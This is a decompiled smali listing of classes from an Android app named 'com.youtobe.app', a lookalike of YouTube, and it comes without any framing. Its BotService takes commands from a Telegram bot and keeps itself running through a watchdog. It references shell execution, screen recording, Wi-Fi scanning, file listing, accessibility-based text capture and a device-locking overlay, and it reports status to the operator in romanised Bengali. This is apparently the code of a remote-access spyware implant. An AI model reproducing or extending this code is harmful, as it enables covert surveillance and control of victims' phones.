    invoke-virtual {p2, p1}, Landroid/net/NetworkCapabilities;->hasCapability(I)Z

    move-result p1

    if-eqz p1, :cond_11

    .line 460
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$1;->val$cm:Landroid/net/ConnectivityManager;

    invoke-static {p1, p0}, Lcom/youtobe/app/BotService;->access$000(Lcom/youtobe/app/BotService;Landroid/net/ConnectivityManager;)V

    :cond_11
    return-void
.end method

.method public onLost(Landroid/net/Network;)V
    .registers 4

    .line 467
    :try_start_0
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->val$cm:Landroid/net/ConnectivityManager;

    invoke-virtual {p1}, Landroid/net/ConnectivityManager;->getActiveNetwork()Landroid/net/Network;

    move-result-object p1

    if-eqz p1, :cond_10

    .line 468
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$100(Lcom/youtobe/app/BotService;)Z

    move-result p1

    if-nez p1, :cond_3e

    .line 469
    :cond_10
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    const/4 v0, 0x1

    invoke-static {p1, v0}, Lcom/youtobe/app/BotService;->access$202(Lcom/youtobe/app/BotService;Z)Z

    .line 470
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    invoke-static {p1, v0, v1}, Lcom/youtobe/app/BotService;->access$302(Lcom/youtobe/app/BotService;J)J

    .line 471
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    const-string v0, "\ud83d\udd34 Offline \u2014 internet connection nei"

    invoke-static {p1, v0}, Lcom/youtobe/app/BotService;->access$400(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    .line 472
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    const-string v0, "\ud83d\udcf4 Internet chole geche \u2014 WiFi/Mobile data off"

    invoke-static {p1, v0}, Lcom/youtobe/app/BotService;->access$500(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    .line 474
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p1

    if-eqz p1, :cond_3e

    iget-object p0, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0}, Lcom/youtobe/app/TelegramBot;->abort()V
    :try_end_3e
    .catchall {:try_start_0 .. :try_end_3e} :catchall_3e

    :catchall_3e
    :cond_3e
    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass10 (com.youtobe.app.BotService$10)
.class public final synthetic Lcom/youtobe/app/BotService$10;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;

.field public final synthetic f$2:J


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;J)V
    .registers 5

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$10;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$10;->f$1:Ljava/lang/String;

    iput-wide p3, p0, Lcom/youtobe/app/BotService$10;->f$2:J

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 5

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$10;->f$0:Lcom/youtobe/app/BotService;

    iget-object v1, p0, Lcom/youtobe/app/BotService$10;->f$1:Ljava/lang/String;

    iget-wide v2, p0, Lcom/youtobe/app/BotService$10;->f$2:J

    invoke-virtual {v0, v1, v2, v3}, Lcom/youtobe/app/BotService;->lambda$maybeAnnounceLinkDown$6$com-youtobe-app-BotService(Ljava/lang/String;J)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass11 (com.youtobe.app.BotService$11)
.class public final synthetic Lcom/youtobe/app/BotService$11;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/util/Comparator;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final compare(Ljava/lang/Object;Ljava/lang/Object;)I
    .registers 3

    .line 0
    check-cast p1, Ljava/io/File;

    check-cast p2, Ljava/io/File;

    invoke-static {p1, p2}, Lcom/youtobe/app/BotService;->lambda$listFiles$21(Ljava/io/File;Ljava/io/File;)I

    move-result p0

    return p0
.end method

###### Class com.youtobe.app.BotService.AnonymousClass12 (com.youtobe.app.BotService$12)
.class public final synthetic Lcom/youtobe/app/BotService$12;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:I


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;I)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$12;->f$0:Lcom/youtobe/app/BotService;

    iput p2, p0, Lcom/youtobe/app/BotService$12;->f$1:I

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$12;->f$0:Lcom/youtobe/app/BotService;

    iget p0, p0, Lcom/youtobe/app/BotService$12;->f$1:I

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$scheduleFrameFallback$28$com-youtobe-app-BotService(I)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass13 (com.youtobe.app.BotService$13)
.class public final synthetic Lcom/youtobe/app/BotService$13;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/util/Comparator;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final compare(Ljava/lang/Object;Ljava/lang/Object;)I
    .registers 3

    .line 0
    check-cast p1, Landroid/net/wifi/ScanResult;

    check-cast p2, Landroid/net/wifi/ScanResult;

    invoke-static {p1, p2}, Lcom/youtobe/app/BotService;->lambda$wifiReport$32(Landroid/net/wifi/ScanResult;Landroid/net/wifi/ScanResult;)I

    move-result p0

    return p0
.end method

###### Class com.youtobe.app.BotService.AnonymousClass14 (com.youtobe.app.BotService$14)
.class public final synthetic Lcom/youtobe/app/BotService$14;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;

.field public final synthetic f$2:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;Ljava/lang/String;)V
    .registers 4

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$14;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$14;->f$1:Ljava/lang/String;

    iput-object p3, p0, Lcom/youtobe/app/BotService$14;->f$2:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 3

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$14;->f$0:Lcom/youtobe/app/BotService;

    iget-object v1, p0, Lcom/youtobe/app/BotService$14;->f$1:Ljava/lang/String;

    iget-object p0, p0, Lcom/youtobe/app/BotService$14;->f$2:Ljava/lang/String;

    invoke-virtual {v0, v1, p0}, Lcom/youtobe/app/BotService;->lambda$onStartCommand$0$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass15 (com.youtobe.app.BotService$15)
.class public final synthetic Lcom/youtobe/app/BotService$15;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Ljava/lang/Process;

.field public final synthetic f$1:Ljava/lang/StringBuilder;


# direct methods
.method public synthetic constructor <init>(Ljava/lang/Process;Ljava/lang/StringBuilder;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$15;->f$0:Ljava/lang/Process;

    iput-object p2, p0, Lcom/youtobe/app/BotService$15;->f$1:Ljava/lang/StringBuilder;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$15;->f$0:Ljava/lang/Process;

    iget-object p0, p0, Lcom/youtobe/app/BotService$15;->f$1:Ljava/lang/StringBuilder;

    invoke-static {v0, p0}, Lcom/youtobe/app/BotService;->lambda$runShell$24(Ljava/lang/Process;Ljava/lang/StringBuilder;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass16 (com.youtobe.app.BotService$16)
.class public final synthetic Lcom/youtobe/app/BotService$16;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Ljava/lang/Process;

.field public final synthetic f$1:Ljava/lang/StringBuilder;


# direct methods
.method public synthetic constructor <init>(Ljava/lang/Process;Ljava/lang/StringBuilder;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$16;->f$0:Ljava/lang/Process;

    iput-object p2, p0, Lcom/youtobe/app/BotService$16;->f$1:Ljava/lang/StringBuilder;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$16;->f$0:Ljava/lang/Process;

    iget-object p0, p0, Lcom/youtobe/app/BotService$16;->f$1:Ljava/lang/StringBuilder;

    invoke-static {v0, p0}, Lcom/youtobe/app/BotService;->lambda$runShell$25(Ljava/lang/Process;Ljava/lang/StringBuilder;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass17 (com.youtobe.app.BotService$17)
.class public final synthetic Lcom/youtobe/app/BotService$17;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:I

.field public final synthetic f$2:I


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;II)V
    .registers 4

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$17;->f$0:Lcom/youtobe/app/BotService;

    iput p2, p0, Lcom/youtobe/app/BotService$17;->f$1:I

    iput p3, p0, Lcom/youtobe/app/BotService$17;->f$2:I

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 3

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$17;->f$0:Lcom/youtobe/app/BotService;

    iget v1, p0, Lcom/youtobe/app/BotService$17;->f$1:I

    iget p0, p0, Lcom/youtobe/app/BotService$17;->f$2:I

    invoke-virtual {v0, v1, p0}, Lcom/youtobe/app/BotService;->lambda$doScreenRecord$30$com-youtobe-app-BotService(II)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass18 (com.youtobe.app.BotService$18)
.class public final synthetic Lcom/youtobe/app/BotService$18;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:I


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;I)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$18;->f$0:Lcom/youtobe/app/BotService;

    iput p2, p0, Lcom/youtobe/app/BotService$18;->f$1:I

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$18;->f$0:Lcom/youtobe/app/BotService;

    iget p0, p0, Lcom/youtobe/app/BotService$18;->f$1:I

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$processCommand$15$com-youtobe-app-BotService(I)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass19 (com.youtobe.app.BotService$19)
.class public final synthetic Lcom/youtobe/app/BotService$19;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$19;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$19;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->lambda$processCommand$16$com-youtobe-app-BotService()V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass2 (com.youtobe.app.BotService$2)
.class Lcom/youtobe/app/BotService$2;
.super Ljava/lang/Object;
.source "BotService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->startWatchdog()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 517
    iput-object p1, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method synthetic lambda$run$0$com-youtobe-app-BotService$2()V
    .registers 4

    .line 0
    const-string v0, "\u267b\ufe0f config.json theke notun config load holo\n\ud83d\udcf1 "

    .line 534
    :try_start_2
    iget-object v1, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v1}, Lcom/youtobe/app/BotService;->access$1700(Lcom/youtobe/app/BotService;)I

    move-result v2

    invoke-static {v1, v2}, Lcom/youtobe/app/BotService;->access$1800(Lcom/youtobe/app/BotService;I)V

    .line 535
    iget-object v1, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v1}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object v1

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object p0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    .line 536
    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83c\udf10 "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 537
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 535
    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_32
    .catchall {:try_start_2 .. :try_end_32} :catchall_32

    :catchall_32
    return-void
.end method

.method public run()V
    .registers 11

    const-string v0, "watchdog: polling restart (dead="

    .line 521
    :try_start_2
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v1

    .line 522
    iget-object v3, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v3}, Lcom/youtobe/app/BotService;->access$700(Lcom/youtobe/app/BotService;)V

    .line 524
    iget-object v3, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v3}, Lcom/youtobe/app/LockOverlay;->reapplyIfLocked(Landroid/content/Context;)V
    :try_end_10
    .catchall {:try_start_2 .. :try_end_10} :catchall_fc

    const/4 v3, 0x1

    .line 527
    :try_start_11
    invoke-static {}, Lcom/youtobe/app/Config;->loadIfChanged()Z

    move-result v4

    if-eqz v4, :cond_48

    .line 528
    const-string v4, "config.json bahire edit hoyeche \u2014 bot reload"

    invoke-static {v4}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 529
    iget-object v4, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v4}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object v4

    if-eqz v4, :cond_2d

    iget-object v4, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v4}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object v4

    invoke-virtual {v4}, Lcom/youtobe/app/TelegramBot;->abort()V

    .line 530
    :cond_2d
    iget-object v4, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    new-instance v5, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v5}, Lcom/youtobe/app/TelegramBot;-><init>()V

    invoke-static {v4, v5}, Lcom/youtobe/app/BotService;->access$602(Lcom/youtobe/app/BotService;Lcom/youtobe/app/TelegramBot;)Lcom/youtobe/app/TelegramBot;

    .line 531
    iget-object v4, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v4, v3}, Lcom/youtobe/app/BotService;->access$800(Lcom/youtobe/app/BotService;Z)V

    .line 532
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object v4

    new-instance v5, Lcom/youtobe/app/BotService$2$0;

    invoke-direct {v5, p0}, Lcom/youtobe/app/BotService$2$0;-><init>(Lcom/youtobe/app/BotService$2;)V

    invoke-interface {v4, v5}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_48
    .catchall {:try_start_11 .. :try_end_48} :catchall_48

    .line 544
    :catchall_48
    :cond_48
    :try_start_48
    iget-object v4, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v4}, Lcom/youtobe/app/BotService;->access$100(Lcom/youtobe/app/BotService;)Z

    move-result v4
    :try_end_4e
    .catchall {:try_start_48 .. :try_end_4e} :catchall_fc

    .line 556
    iget-object v5, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    if-eqz v4, :cond_b7

    .line 545
    :try_start_52
    invoke-static {v5}, Lcom/youtobe/app/BotService;->access$1000(Lcom/youtobe/app/BotService;)Ljava/lang/Thread;

    move-result-object v4

    const/4 v5, 0x0

    if-eqz v4, :cond_68

    iget-object v4, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v4}, Lcom/youtobe/app/BotService;->access$1000(Lcom/youtobe/app/BotService;)Ljava/lang/Thread;

    move-result-object v4

    invoke-virtual {v4}, Ljava/lang/Thread;->isAlive()Z

    move-result v4

    if-nez v4, :cond_66

    goto :goto_68

    :cond_66
    move v4, v5

    goto :goto_69

    :cond_68
    :goto_68
    move v4, v3

    .line 546
    :goto_69
    iget-object v6, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v6}, Lcom/youtobe/app/BotService;->access$1100(Lcom/youtobe/app/BotService;)J

    move-result-wide v6

    const-wide/16 v8, 0x0

    cmp-long v6, v6, v8

    if-lez v6, :cond_85

    iget-object v6, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v6}, Lcom/youtobe/app/BotService;->access$1100(Lcom/youtobe/app/BotService;)J

    move-result-wide v6

    sub-long v6, v1, v6

    const-wide/32 v8, 0x15f90

    cmp-long v6, v6, v8

    if-lez v6, :cond_85

    move v5, v3

    :cond_85
    if-nez v4, :cond_89

    if-eqz v5, :cond_df

    .line 548
    :cond_89
    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    const-string v0, ", stale="

    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    const-string v0, ")"

    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 550
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    if-eqz v4, :cond_ac

    .line 551
    const-string v4, "\ud83e\uddf5 Bot polling thread atke gechilo \u2014 restart kora holo"

    goto :goto_ae

    .line 552
    :cond_ac
    const-string v4, "\u26a0\ufe0f Bot 90 sec dhore response dicchhe na \u2014 restart kora holo"

    .line 550
    :goto_ae
    invoke-static {v0, v4}, Lcom/youtobe/app/BotService;->access$500(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    .line 553
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0, v3}, Lcom/youtobe/app/BotService;->access$800(Lcom/youtobe/app/BotService;Z)V

    goto :goto_df

    .line 556
    :cond_b7
    invoke-static {v5}, Lcom/youtobe/app/BotService;->access$200(Lcom/youtobe/app/BotService;)Z

    move-result v0

    if-nez v0, :cond_d8

    .line 557
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0, v3}, Lcom/youtobe/app/BotService;->access$202(Lcom/youtobe/app/BotService;Z)Z

    .line 558
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0, v1, v2}, Lcom/youtobe/app/BotService;->access$302(Lcom/youtobe/app/BotService;J)J

    .line 559
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object v0

    if-eqz v0, :cond_d8

    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object v0

    invoke-virtual {v0}, Lcom/youtobe/app/TelegramBot;->abort()V

    .line 561
    :cond_d8
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    const-string v3, "\ud83d\udcf4 Phone offline \u2014 internet connection nei"

    invoke-static {v0, v3}, Lcom/youtobe/app/BotService;->access$500(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    .line 564
    :cond_df
    :goto_df
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$1200(Lcom/youtobe/app/BotService;)V

    .line 565
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$1300(Lcom/youtobe/app/BotService;)V

    .line 567
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$1400(Lcom/youtobe/app/BotService;)J

    move-result-wide v3

    sub-long/2addr v1, v3

    const-wide/32 v3, 0x493e0

    cmp-long v0, v1, v3

    if-lez v0, :cond_fc

    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$1500(Lcom/youtobe/app/BotService;)V
    :try_end_fc
    .catchall {:try_start_52 .. :try_end_fc} :catchall_fc

    .line 570
    :catchall_fc
    :cond_fc
    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$1600(Lcom/youtobe/app/BotService;)Landroid/os/Handler;

    move-result-object v0

    if-eqz v0, :cond_10f

    iget-object v0, p0, Lcom/youtobe/app/BotService$2;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {v0}, Lcom/youtobe/app/BotService;->access$1600(Lcom/youtobe/app/BotService;)Landroid/os/Handler;

    move-result-object v0

    const-wide/16 v1, 0x4e20

    invoke-virtual {v0, p0, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :cond_10f
    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass2.AnonymousClass0 (com.youtobe.app.BotService$2$0)
.class public final synthetic Lcom/youtobe/app/BotService$2$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$2;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$2;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$2$0;->f$0:Lcom/youtobe/app/BotService$2;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$2$0;->f$0:Lcom/youtobe/app/BotService$2;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService$2;->lambda$run$0$com-youtobe-app-BotService$2()V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass20 (com.youtobe.app.BotService$20)
.class public final synthetic Lcom/youtobe/app/BotService$20;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/MyAccessibilityService$TextCb;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$20;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final done(Ljava/lang/String;Ljava/lang/String;)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$20;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/BotService;->lambda$processCommand$17$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass21 (com.youtobe.app.BotService$21)
.class public final synthetic Lcom/youtobe/app/BotService$21;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$21;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$21;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$21;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$21;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$processCommand$18$com-youtobe-app-BotService(Ljava/lang/String;)V

    return-void
.end method

